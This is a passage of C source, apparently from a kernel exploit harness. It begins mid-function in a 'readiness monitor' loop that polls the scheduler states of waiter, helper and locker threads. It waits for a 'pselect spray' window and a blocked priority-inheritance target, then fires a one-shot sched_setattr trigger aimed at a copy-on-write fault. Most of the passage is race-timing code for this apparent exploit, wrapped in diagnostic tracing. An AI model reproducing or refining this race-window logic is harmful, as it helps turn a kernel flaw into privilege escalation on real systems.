      sample.gate_after = atomic_load_explicit(&monitor->trigger_gate,
                                               memory_order_acquire);
      sample.runnable_after = atomic_load_explicit(
          &monitor->runnable_after_gate, memory_order_acquire);
      sample.pselect_after = atomic_load_explicit(
          &monitor->pselect_active, memory_order_acquire);
      errno = sample_saved_errno;
      readiness_consumer_state_mark(monitor, &sample);
    }
#endif
#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
    int waiter_state_changed =
        polls == 1 || last_state != previous_state;
    if ((schedstat_active_before || schedstat_active_after) &&
        ((polls % 4) == 0 || waiter_state_changed || task_state == 'D')) {
      readiness_schedstat_record(&monitor->waiter_schedstat,
                                 waiter_schedstat_fd, task_state, polls,
                                 schedstat_active_after);
    }
#endif
#if defined(RMG_DIAG_READINESS_STATE_TRACE)
#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE
    if (polls == 1 || passive_gate_before || passive_gate_after ||
        passive_active_before || passive_active_after) {
      readiness_monitor_state_sample_mark(
          monitor, 0, monitor->tid, task_state, polls, task_last_cpu,
          passive_runnable_before, passive_runnable_after,
          passive_gate_before, passive_gate_after, passive_active_before,
          passive_active_after, sched_getcpu(), passive_sample_at_us,
          core_ctl_sample_poll, core_ctl_at_us, core_ctl_online_mask,
          core_ctl_isolated_mask, core_ctl_errno);
    }
#else
    if (polls == 1 || last_state != previous_state) {
      int gate = atomic_load_explicit(&monitor->trigger_gate,
                                      memory_order_acquire);
      int pselect_active = atomic_load_explicit(&monitor->pselect_active,
                                                memory_order_acquire);
      readiness_monitor_state_mark(monitor, 0, monitor->tid, task_state,
                                   polls, gate, pselect_active, sched_getcpu(),
                                   readiness_now_us());
    }
#endif
#endif
#if defined(RMG_DIAG_PI_HELPER_STATE_TRACE_ACTIVE)
#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE
    int helper_last_cpu = -1;
    int helper_gate_before = atomic_load_explicit(&monitor->trigger_gate,
                                                  memory_order_acquire);
    int helper_runnable_before = atomic_load_explicit(
        &monitor->runnable_after_gate, memory_order_acquire);
    int helper_pselect_before = atomic_load_explicit(
        &monitor->pselect_active, memory_order_acquire);
    int helper_observer_cpu = sched_getcpu();
    char helper_state = readiness_task_state_cpu(helper_fd,
                                                 &helper_last_cpu, NULL);
    int helper_gate_after = atomic_load_explicit(&monitor->trigger_gate,
                                                 memory_order_acquire);
    int helper_runnable_after = atomic_load_explicit(
        &monitor->runnable_after_gate, memory_order_acquire);
    int helper_pselect_after = atomic_load_explicit(
        &monitor->pselect_active, memory_order_acquire);
    long long helper_sample_at_us = readiness_now_us();
#else
#if defined(RMG_DIAG_LIVE_HELPER_WCHAN_TRACE) && \
    RMG_DIAG_LIVE_HELPER_WCHAN_TRACE
    int helper_gate_before = atomic_load_explicit(&monitor->trigger_gate,
                                                  memory_order_acquire);
    int helper_pselect_before = atomic_load_explicit(
        &monitor->pselect_active, memory_order_acquire);
    long long helper_sample_at_us = readiness_now_us();
#endif
    char helper_state = readiness_task_state(helper_fd);
#if defined(RMG_DIAG_LIVE_HELPER_WCHAN_TRACE) && \
    RMG_DIAG_LIVE_HELPER_WCHAN_TRACE
    int helper_gate_after = atomic_load_explicit(&monitor->trigger_gate,
                                                 memory_order_acquire);
    int helper_pselect_after = atomic_load_explicit(
        &monitor->pselect_active, memory_order_acquire);
#endif
#endif
    if (atomic_load_explicit(&monitor->stop, memory_order_acquire))
      break;
    unsigned long long helper_polls = ++monitor->helper_polls;
#if !defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) || \
    !RMG_DIAG_COW_PER_SAMPLE_TRACE || \
    (defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE)
    int previous_helper_state = monitor->helper_last_state;
#endif
    monitor->helper_last_state =
        (int)(unsigned char)helper_state;
    if (helper_polls == 1)
      monitor->helper_first_state = monitor->helper_last_state;
#if defined(RMG_DIAG_LIVE_HELPER_WCHAN_TRACE) && \
    RMG_DIAG_LIVE_HELPER_WCHAN_TRACE
    if (helper_state == 'D' && helper_gate_after)
      helper_d_streak++;
    else
      helper_d_streak = 0;
    if (!monitor->live_d_helper_wchan_captured && helper_state == 'D' &&
        helper_gate_before && helper_gate_after && helper_pselect_before &&
        helper_pselect_after) {
      /* Read wchan before the other procfs trace reads or sample logging. */
      monitor->live_d_helper_wchan_captured = 1;
      readiness_trace_live_helper_wchan(
          monitor, helper_polls, fd, helper_d_streak, helper_state,
          helper_sample_at_us, helper_gate_before, helper_gate_after,
          helper_pselect_before, helper_pselect_after,
          "helper-D-first-sample");
    }
#endif
#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE
    if (helper_polls == 1 || helper_gate_before || helper_gate_after ||
        helper_pselect_before || helper_pselect_after) {
      readiness_monitor_state_sample_mark(
          monitor, 1, monitor->helper_tid, helper_state, helper_polls,
          helper_last_cpu, helper_runnable_before, helper_runnable_after,
          helper_gate_before, helper_gate_after,
          helper_pselect_before, helper_pselect_after, helper_observer_cpu,
          helper_sample_at_us, core_ctl_sample_poll, core_ctl_at_us,
          core_ctl_online_mask, core_ctl_isolated_mask, core_ctl_errno);
    }
#else
    if (helper_polls == 1 ||
        monitor->helper_last_state != previous_helper_state) {
      int gate = atomic_load_explicit(&monitor->trigger_gate,
                                      memory_order_acquire);
      int pselect_active = atomic_load_explicit(&monitor->pselect_active,
                                                memory_order_acquire);
      readiness_monitor_state_mark(
          monitor, 1, monitor->helper_tid, helper_state, helper_polls, gate,
          pselect_active, sched_getcpu(), readiness_now_us());
    }
#endif
#if defined(RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE) && \
    RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE
    int helper_trigger_gate = atomic_load_explicit(
        &monitor->trigger_gate, memory_order_acquire);
    int helper_trigger_pselect_active = atomic_load_explicit(
        &monitor->pselect_active, memory_order_acquire);
#if defined(RMG_DIAG_LIVE_HELPER_PSELECT_SNAPSHOT) && \
    RMG_DIAG_LIVE_HELPER_PSELECT_SNAPSHOT
    if (!monitor->live_pselect_helper_syscall_captured &&
        helper_trigger_gate && helper_trigger_pselect_active) {
      monitor->live_pselect_helper_syscall_captured = 1;
      readiness_trace_live_helper_syscall(monitor, helper_polls, fd,
                                          "pselect-active");
    }
    if (!monitor->live_pselect_helper_wchan_captured &&
        helper_gate_before && helper_gate_after && helper_pselect_before &&
        helper_pselect_after) {
      monitor->live_pselect_helper_wchan_captured = 1;
      readiness_trace_live_helper_wchan(
          monitor, helper_polls, fd, helper_d_streak, helper_state,
          helper_sample_at_us, helper_gate_before, helper_gate_after,
          helper_pselect_before, helper_pselect_after, "pselect-active");
    }
#endif
    if (!monitor->live_d_helper_syscall_captured &&
        helper_state == 'D' && helper_trigger_gate &&
        helper_trigger_pselect_active) {
      monitor->live_d_helper_syscall_captured = 1;
      readiness_trace_live_helper_syscall(monitor, helper_polls, fd,
                                          "helper-D");
    }
#endif
#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
    int helper_pselect_active = atomic_load_explicit(
        &monitor->pselect_active, memory_order_acquire);
    int helper_state_changed =
        helper_polls == 1 ||
        monitor->helper_last_state != previous_helper_state;
    if ((schedstat_active_before || schedstat_active_after ||
         helper_pselect_active) &&
        ((helper_polls % 4) == 0 || helper_state_changed ||
         helper_state == 'D')) {
      readiness_schedstat_record(&monitor->helper_schedstat,
                                 helper_schedstat_fd, helper_state,
                                 helper_polls, helper_pselect_active);
    }
#endif
    if (helper_state == 'D')
      monitor->helper_blocked_samples++;
#endif
#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && RMG_DIAG_PASSIVE_COW_OBSERVER
    if (passive_sample_due && passive_gate_before && passive_active_before &&
        passive_gate_after && passive_active_after) {
      int sampled_state = (int)(unsigned char)task_state;
#if !defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) || \
    !RMG_DIAG_COW_PER_SAMPLE_TRACE
      int previous_pselect_state = monitor->pselect_last_state;
#endif
      unsigned long long pselect_sample = ++monitor->pselect_state_samples;
      int observer_cpu = sched_getcpu();
      if (pselect_sample == 1) {
        monitor->pselect_first_state = sampled_state;
        monitor->pselect_first_sample_us = passive_sample_at_us;
        monitor->pselect_first_observer_cpu = observer_cpu;
      }
      monitor->pselect_last_state = sampled_state;
      monitor->pselect_last_sample_us = passive_sample_at_us;
      monitor->pselect_last_observer_cpu = observer_cpu;
#if !defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) || \
    !RMG_DIAG_COW_PER_SAMPLE_TRACE
      if (pselect_sample == 1 || sampled_state != previous_pselect_state) {
        readiness_monitor_state_mark(
            monitor, 0, monitor->tid, task_state, polls, passive_gate_after,
            passive_active_after, observer_cpu, passive_sample_at_us);
      }
#endif
    }
#endif
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && \
    RMG_DIAG_COW_PER_SAMPLE_TRACE
    int locker_last_cpu = -1;
    int locker_gate_before = atomic_load_explicit(
        &monitor->trigger_gate, memory_order_acquire);
    int locker_runnable_before = atomic_load_explicit(
        &monitor->runnable_after_gate, memory_order_acquire);
    int locker_pselect_before = atomic_load_explicit(
        &monitor->pselect_active, memory_order_acquire);
    int locker_observer_cpu = sched_getcpu();
    char locker_state = readiness_task_state_cpu(locker_fd,
                                                 &locker_last_cpu, NULL);
    int locker_gate_after = atomic_load_explicit(
        &monitor->trigger_gate, memory_order_acquire);
    int locker_runnable_after = atomic_load_explicit(
        &monitor->runnable_after_gate, memory_order_acquire);
    int locker_pselect_after = atomic_load_explicit(
        &monitor->pselect_active, memory_order_acquire);
    long long locker_sample_at_us = readiness_now_us();
#else
    char locker_state = readiness_task_state(locker_fd);
#endif
    if (atomic_load_explicit(&monitor->stop, memory_order_acquire))
      break;
    unsigned long long locker_polls = ++monitor->locker_polls;
#if !defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) || \
    !RMG_DIAG_COW_PER_SAMPLE_TRACE
    int previous_locker_state = monitor->locker_last_state;
#endif
    monitor->locker_last_state = (int)(unsigned char)locker_state;
    if (locker_polls == 1)
      monitor->locker_first_state = monitor->locker_last_state;
#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && \
    RMG_DIAG_COW_PER_SAMPLE_TRACE
    if (locker_polls == 1 || locker_gate_before || locker_gate_after ||
        locker_pselect_before || locker_pselect_after) {
      readiness_monitor_state_sample_mark(
          monitor, 2,
          atomic_load_explicit(&monitor->locker_tid, memory_order_acquire),
          locker_state, locker_polls, locker_last_cpu,
          locker_runnable_before, locker_runnable_after, locker_gate_before,
          locker_gate_after, locker_pselect_before, locker_pselect_after,
          locker_observer_cpu, locker_sample_at_us, core_ctl_sample_poll,
          core_ctl_at_us, core_ctl_online_mask, core_ctl_isolated_mask,
          core_ctl_errno);
    }
#else
    if (locker_polls == 1 ||
        monitor->locker_last_state != previous_locker_state) {
      int gate = atomic_load_explicit(&monitor->trigger_gate,
                                      memory_order_acquire);
      int pselect_active = atomic_load_explicit(&monitor->pselect_active,
                                                memory_order_acquire);
      readiness_monitor_state_mark(
          monitor, 2,
          atomic_load_explicit(&monitor->locker_tid, memory_order_acquire),
          locker_state, locker_polls, gate, pselect_active, sched_getcpu(),
          readiness_now_us());
    }
#endif
    if (locker_state == 'D') {
      int gate = atomic_load_explicit(&monitor->trigger_gate,
                                      memory_order_acquire);
      int pselect_active = atomic_load_explicit(&monitor->pselect_active,
                                                memory_order_acquire);
      monitor->locker_blocked_samples++;
      readiness_record_locker_block_sample(monitor, locker_state,
                                           locker_polls, gate,
                                           pselect_active);
    }
#endif
    if (atomic_load_explicit(&monitor->trigger_gate,
                             memory_order_acquire) && task_state == 'R' &&
        !atomic_exchange_explicit(&monitor->runnable_after_gate, 1,
                                  memory_order_acq_rel)) {
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
      monitor->runnable_after_gate_polls = polls;
#endif
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
      readiness_trace_mark(READINESS_TRACE_POST_GATE_RUNNABLE,
                           (int)polls);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-monitor-post-gate-runnable",
                          monitor->tid, polls);
#endif
    }
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
    if (polls == 1) {
      readiness_trace_mark(READINESS_TRACE_MONITOR_FIRST_STATE,
                           (int)(unsigned char)task_state);
      monitor->first_state = first_state;
      atomic_store_explicit(&monitor->sample_ready, 1,
                            memory_order_release);
    }
#endif
#if defined(RMG_DIAG_PI_OWNER_TARGET) && RMG_DIAG_PI_OWNER_TARGET
    /* The PI-owner target can sleep interruptibly in S while blocked on the
     * futex. In this guarded route, observe S or D only during the active
     * pselect window before applying the one-shot scheduler trigger. */
    if (task_state == 'D' || task_state == 'S') {
#else
    if (task_state == 'D') {
#endif
      int trigger_gate = atomic_load_explicit(&monitor->trigger_gate,
                                              memory_order_acquire);
      int runnable_after_gate = atomic_load_explicit(
          &monitor->runnable_after_gate, memory_order_acquire);
      int pselect_active = atomic_load_explicit(&monitor->pselect_active,
                                                memory_order_acquire);
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
      if (task_state == 'D' && trigger_gate && pselect_active &&
          !dstate_trace_recorded) {
        dstate_trace_recorded = 1;
        dstate_trace_pending = 1;
        readiness_trace_mark(
            READINESS_TRACE_MONITOR_DSTATE_DECISION,
            readiness_trace_monitor_value(polls, trigger_gate,
                                          runnable_after_gate,
                                          pselect_active, 0, 0, 0));
      }
#endif
#if defined(RMG_DIAG_LIVE_WCHAN_TRACE) && RMG_DIAG_LIVE_WCHAN_TRACE
      int wchan_capture_ready = trigger_gate && pselect_active;
#if !defined(RMG_DIAG_PI_OWNER_TARGET) || !RMG_DIAG_PI_OWNER_TARGET
      wchan_capture_ready = wchan_capture_ready && runnable_after_gate;
#endif
      if (!monitor->live_d_wchan_captured && wchan_capture_ready) {
        monitor->live_d_wchan_captured = 1;
        readiness_trace_live_wchan(monitor, task_state, polls,
                                   trigger_gate, runnable_after_gate,
                                   pselect_active, fd);
      }
#endif
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
      if (!monitor->block_seen)
        readiness_record_block_sample(monitor, task_state, polls,
                                      trigger_gate, runnable_after_gate,
                                      pselect_active, fd);
#endif
#if defined(RMG_DIAG_PI_OWNER_TARGET) && RMG_DIAG_PI_OWNER_TARGET
      /* The rt-mutex owner is expected to be blocked before the route gate
       * opens. Wait until the pselect spray is active, then trigger against
       * this PI-blocked task; its earlier D-state is not a route failure. */
      int pselect_active_gate_recheck = -1;
      if (trigger_gate && pselect_active)
        pselect_active_gate_recheck = atomic_load_explicit(
            &monitor->pselect_active, memory_order_acquire);
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
      if (dstate_trace_pending) {
        readiness_trace_mark(
            READINESS_TRACE_MONITOR_PSELECT_GATE_RECHECK,
            readiness_trace_monitor_value(
                polls, trigger_gate, runnable_after_gate, pselect_active,
                pselect_active_gate_recheck >= 0,
                pselect_active_gate_recheck > 0, 0));
        if (!trigger_gate || !pselect_active ||
            !pselect_active_gate_recheck)
          dstate_trace_pending = 0;
      }
#endif
      if (!trigger_gate || !pselect_active ||
          !pselect_active_gate_recheck)
        continue;
#else
      if (!trigger_gate) {
        atomic_store_explicit(&monitor->pre_gate_block, 1,
                              memory_order_release);
#if !defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY
        readiness_log_task_wchan(monitor->tid);
#endif
        pr_info("readiness monitor pre-gate block tid=%d polls=%llu "
                "gate=%d runnable_after_gate=%d\n",
                monitor->tid, polls, trigger_gate, runnable_after_gate);
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
        readiness_trace_mark(READINESS_TRACE_MONITOR_BLOCKED,
                             (int)polls);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
        rmg_diag_checkpoint("readiness-monitor-pre-gate-block",
                            monitor->tid, polls);
#endif
        break;
      }
#endif
#if !defined(RMG_DIAG_PI_OWNER_TARGET) || !RMG_DIAG_PI_OWNER_TARGET
      if (!runnable_after_gate) {
        if (!pselect_active ||
            !atomic_load_explicit(&monitor->pselect_active,
                                  memory_order_acquire)) {
          monitor->post_pselect_block = 1;
          monitor->post_pselect_block_polls = polls;
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
          readiness_trace_mark(READINESS_TRACE_MONITOR_POST_PSELECT,
                               (int)polls);
#endif
        }
        atomic_store_explicit(&monitor->pre_gate_block, 1,
                              memory_order_release);
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
        readiness_trace_mark(READINESS_TRACE_MONITOR_BLOCKED, (int)polls);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
        rmg_diag_checkpoint("readiness-monitor-block-before-runnable",
                            monitor->tid, polls);
#endif
        break;
      }
#endif
      /* A qualifying sleep-state sample counts as the intended waitpoint
       * only while the target is still inside pselect. Recheck after sampling
       * so later diagnostic proc reads cannot be mistaken for the COW fault. */
      int pselect_active_after_sample = atomic_load_explicit(
          &monitor->pselect_active, memory_order_acquire);
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
      if (dstate_trace_pending) {
        int monitor_stopped = atomic_load_explicit(&monitor->stop,
                                                   memory_order_acquire);
        readiness_trace_mark(
            READINESS_TRACE_MONITOR_PSELECT_FINAL_RECHECK,
            readiness_trace_monitor_value(
                polls, trigger_gate, runnable_after_gate, pselect_active, 1,
                pselect_active_after_sample, monitor_stopped));
        dstate_trace_pending = 0;
      }
#endif
      if (!pselect_active || !pselect_active_after_sample) {
        monitor->post_pselect_block = 1;
        monitor->post_pselect_block_polls = polls;
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
        readiness_trace_mark(READINESS_TRACE_MONITOR_POST_PSELECT,
                             (int)polls);
#endif
        break;
      }
      blocked_samples++;
      atomic_store_explicit(&monitor->saw_block, 1, memory_order_release);
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
      readiness_trace_mark(READINESS_TRACE_MONITOR_BLOCKED, (int)polls);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-monitor-blocked", monitor->tid, polls);
#endif
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
#if defined(RMG_DIAG_RAW_PAYLOAD_SNAPSHOT) && \
    RMG_DIAG_RAW_PAYLOAD_SNAPSHOT
      if (!atomic_exchange_explicit(&monitor->payload_snapshot_done, 1,
                                    memory_order_acq_rel)) {
        rmg_diag_checkpoint("payload-snapshot-waitpoint",
                            monitor->tid, polls);
        route_payload_snapshot("pselect-blocked-no-sched");
        rmg_diag_checkpoint("payload-snapshot-waitpoint-done",
                            monitor->tid, polls);
      }
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-monitor-sched-skipped", monitor->tid,
                          polls);
#endif
      continue;
#else
      if (!atomic_load_explicit(&monitor->pselect_active,
                                memory_order_acquire)) {
        monitor->post_pselect_block = 1;
        monitor->post_pselect_block_polls = polls;
        monitor->sched_ret = -1;
        monitor->sched_errno = ECANCELED;
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
        readiness_trace_mark(READINESS_TRACE_MONITOR_POST_PSELECT,
                             (int)polls);
#endif
        break;
      }
#if defined(RMG_DIAG_COW_CORE_CTL_REQUIRE_MASKS) && \
    RMG_DIAG_COW_CORE_CTL_REQUIRE_MASKS
      unsigned long long core_ctl_available_mask =
          core_ctl_online_mask & ~core_ctl_isolated_mask;
      int core_ctl_mask_match = core_ctl_errno == 0 &&
          core_ctl_online_mask == 0xffULL &&
          core_ctl_isolated_mask == 0x90ULL &&
          core_ctl_available_mask == 0x6fULL &&
          core_ctl_sample_poll == polls;
      pr_info("readiness core_ctl trigger gate route=%d poll=%llu "
              "decision=%s sample_poll=%llu sample_at_us=%lld "
              "errno=%d online=%016llx isolated=%016llx "
              "available=%016llx\n",
              monitor->seq, polls,
              core_ctl_mask_match ? "match" : "skip",
              core_ctl_sample_poll, core_ctl_at_us, core_ctl_errno,
              core_ctl_online_mask, core_ctl_isolated_mask,
              core_ctl_available_mask);
      if (!core_ctl_mask_match) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
        rmg_diag_checkpoint("readiness-core-ctl-trigger-gate-skip",
                            core_ctl_available_mask,
                            core_ctl_isolated_mask);
#endif
        continue;
      }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-core-ctl-trigger-gate-match",
                          core_ctl_available_mask,
                          core_ctl_isolated_mask);
#endif
#endif
#if defined(RMG_DIAG_COW_CORE_CTL_REQUIRE_ROLES) && \
    RMG_DIAG_COW_CORE_CTL_REQUIRE_ROLES
      unsigned long long core_ctl_roles_available_mask =
          core_ctl_online_mask & ~core_ctl_isolated_mask;
      int waiter_cpu = atomic_load_explicit(&route_waiter_core,
                                            memory_order_acquire);
      int helper_cpu = monitor->helper_core;
#if RMG_DIAG_PI_DYNAMIC_ROUTE_HELPER
      helper_cpu = __atomic_load_n(&rmg_diag_pi_selected_passive_helper_cpu,
                                   __ATOMIC_ACQUIRE);
#endif
      int roles_valid = waiter_cpu >= 0 && waiter_cpu < 64 &&
                        helper_cpu >= 0 && helper_cpu < 64 &&
                        waiter_cpu != helper_cpu;
      unsigned long long required_roles = roles_valid
          ? (1ULL << waiter_cpu) | (1ULL << helper_cpu) : 0;
      int roles_available = core_ctl_errno == 0 && roles_valid &&
          (core_ctl_roles_available_mask & required_roles) == required_roles &&
          core_ctl_sample_poll == polls;
      pr_info("readiness core_ctl role gate route=%d poll=%llu "
              "decision=%s sample_poll=%llu sample_at_us=%lld "
              "errno=%d waiter=%d helper=%d helper_predicted=%d "
              "required_roles=%016llx "
              "online=%016llx isolated=%016llx available=%016llx\n",
              monitor->seq, polls, roles_available ? "match" : "skip",
              core_ctl_sample_poll, core_ctl_at_us, core_ctl_errno,
              waiter_cpu, helper_cpu, monitor->helper_core, required_roles,
              core_ctl_online_mask, core_ctl_isolated_mask,
              core_ctl_roles_available_mask);
      if (!roles_available) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
        rmg_diag_checkpoint("readiness-core-ctl-role-gate-skip",
                            core_ctl_roles_available_mask, required_roles);
#endif
        continue;
      }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-core-ctl-role-gate-match",
                          core_ctl_roles_available_mask, required_roles);
#endif
#endif
      atomic_fetch_add(&consumer_calls, 1);
#if (defined(RMG_DIAG_PI_PROBE_ONLY) && RMG_DIAG_PI_PROBE_ONLY) || \
    (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY)
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-monitor-sched-enter", monitor->tid,
                          polls);
#endif
      long long start_us = readiness_now_us();
      errno = 0;
#if defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && RMG_DIAG_UCLAMP_TRIGGER_ONLY
      struct sched_uclamp_call_trace *trace = &monitor->uclamp_trace;
      trace->recorded = 1;
      trace->tid = monitor->tid;
      trace->poll = polls;
      trace->waiter_state = (int)(unsigned char)task_state;
      trace->trigger_gate = trigger_gate;
      trace->runnable_after_gate = runnable_after_gate;
      trace->pselect_active = pselect_active;
      trace->pselect_active_after_sample = pselect_active_after_sample;
#if defined(RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE) && \
    RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE
      trace->stat_priority_before = task_stat_priority;
      trace->stat_priority_after = -1;
#endif
      trace->call_start_us = start_us;
      monitor->sched_ret =
          sched_setattr_tid_uclamp_nochange(monitor->tid, trace);
#else
      monitor->sched_ret = sched_setattr_tid_nochange(monitor->tid);
#endif
#else
      int nice = monitor->seq * 7;
      if (nice > 19)
        nice = 19;
      long long start_us = readiness_now_us();
      errno = 0;
      monitor->sched_ret = sched_setattr_tid(monitor->tid, nice);
#endif
      monitor->sched_errno = errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-monitor-sched",
                          (unsigned long long)monitor->sched_ret,
                          monitor->sched_errno);
#endif
      long long walk_end_us = readiness_now_us();
      long long walk_us = walk_end_us - start_us;
      if (walk_us < 0)
        walk_us = 0;
      if (walk_us > 1000000)
        walk_us = 1000000;
      atomic_store(&consumer_walk_us, (int)walk_us);
#if defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && RMG_DIAG_UCLAMP_TRIGGER_ONLY
      trace->call_end_us = walk_end_us;
      trace->call_us = (int)walk_us;
#endif
#if defined(RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE) && \
    RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE && \
    defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && \
    RMG_DIAG_UCLAMP_TRIGGER_ONLY
      int saved_errno = errno;
      (void)readiness_task_state_cpu(fd, NULL,
                                     &monitor->uclamp_trace.stat_priority_after);
      errno = saved_errno;
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-monitor-sched-time",
                          (unsigned long long)walk_us, monitor->tid);
#endif
      if (monitor->sched_ret == 0)
        atomic_fetch_add(&consumer_success, 1);
      break;
#endif
    }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    if (polls % 10000 == 0)
      rmg_diag_checkpoint("readiness-monitor-progress", polls,
                          (unsigned long long)(unsigned char)task_state);
#endif
  }

#if defined(RMG_DIAG_COW_CORE_CTL_SNAPSHOT_ONLY) && \
    RMG_DIAG_COW_CORE_CTL_SNAPSHOT_ONLY
  {
    int saved_errno = errno;
    core_ctl_errno = readiness_core_ctl_masks(
        core_ctl_fd, &core_ctl_online_mask, &core_ctl_isolated_mask);
    core_ctl_sample_poll = polls;
    core_ctl_at_us = readiness_now_us();
#if defined(RMG_DIAG_COW_ISOLATE_TRACE) && RMG_DIAG_COW_ISOLATE_TRACE
    readiness_log_cpu_isolation(polls, core_ctl_sample_poll,
                                core_ctl_at_us);
#endif
    errno = saved_errno;
  }
#endif

  monitor->polls = polls;
  monitor->blocked_samples = blocked_samples;
  monitor->first_state = first_state;
  monitor->last_state = last_state;
  close(fd);
#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_TRACE
  if (monitor->active_wchan_fd >= 0)
    close(monitor->active_wchan_fd);
  monitor->active_wchan_fd = -1;
#endif
#if defined(RMG_DIAG_COW_CONSUMER_STATE_TRACE) && \
    RMG_DIAG_COW_CONSUMER_STATE_TRACE
  if (monitor->consumer_stat_fd >= 0)
    close(monitor->consumer_stat_fd);
#endif
#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE
  if (core_ctl_fd >= 0)
    close(core_ctl_fd);
#endif
#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
  readiness_schedstat_flush(&monitor->waiter_schedstat, "waiter",
                            monitor->tid, monitor->seq);
  if (waiter_schedstat_fd >= 0)
    close(waiter_schedstat_fd);
#endif
#if defined(RMG_DIAG_PI_HELPER_STATE_TRACE_ACTIVE)
  pr_info("readiness mprotect-helper observer tid=%d open_errno=%d "
          "polls=%llu blocked_samples=%llu first_state=%d last_state=%d\n",
          monitor->helper_tid, monitor->helper_open_errno,
          monitor->helper_polls, monitor->helper_blocked_samples,
          monitor->helper_first_state, monitor->helper_last_state);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  char helper_detail[128];
  snprintf(helper_detail, sizeof(helper_detail),
           "open_errno=%d,polls=%llu,blocked_samples=%llu,first_state=%d,last_state=%d",
           monitor->helper_open_errno, monitor->helper_polls,
           monitor->helper_blocked_samples, monitor->helper_first_state,
           monitor->helper_last_state);
  rmg_diag_checkpoint_text("readiness-monitor-helper-summary",
                           monitor->helper_tid, monitor->helper_polls,
                           helper_detail);
#endif
  close(helper_fd);
#if defined(RMG_DIAG_LIVE_HELPER_WCHAN_TRACE) && \
    RMG_DIAG_LIVE_HELPER_WCHAN_TRACE
  if (monitor->helper_wchan_fd >= 0)
    close(monitor->helper_wchan_fd);
  monitor->helper_wchan_fd = -1;
#endif
#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
  readiness_schedstat_flush(&monitor->helper_schedstat,
                            "mprotect-helper", monitor->helper_tid,
                            monitor->seq);
  if (helper_schedstat_fd >= 0)
    close(helper_schedstat_fd);
#endif
#endif
